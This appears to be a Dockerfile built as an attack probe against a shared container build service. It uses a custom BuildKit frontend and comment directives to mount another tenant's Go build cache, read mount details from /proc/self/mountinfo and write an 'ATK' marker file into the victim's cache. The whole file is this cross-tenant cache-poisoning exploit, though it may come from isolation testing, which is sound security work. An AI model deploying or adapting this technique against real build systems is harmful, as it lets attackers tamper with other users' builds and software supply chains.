# syntax=ghcr.io/vladislavtsytrikov/bbfe-f6e91deb:2
# BBKEY=9f4759aff1d8e25c42524a84d99094a0//root/.cache/go-build,e2c25b37199078bc7bda87f7cd7c8127//root/.cache/go-build
# BBBASE=docker.io/library/python:3.12-slim
# BBCMD={ echo RUN go553d4a; echo VICKEY $(grep -m1 ' /vc0 ' /proc/self/mountinfo); echo OWNKEY $(grep -m1 ' /vc1 ' /proc/self/mountinfo); echo ATK-go553d4a > /vc0/atk-go.txt; echo WROTE $(cat /vc0/atk-go.txt); } > /bbreport.txt
# BBRUNCMD=while :; do cat /bbreport.txt; sleep 60; done
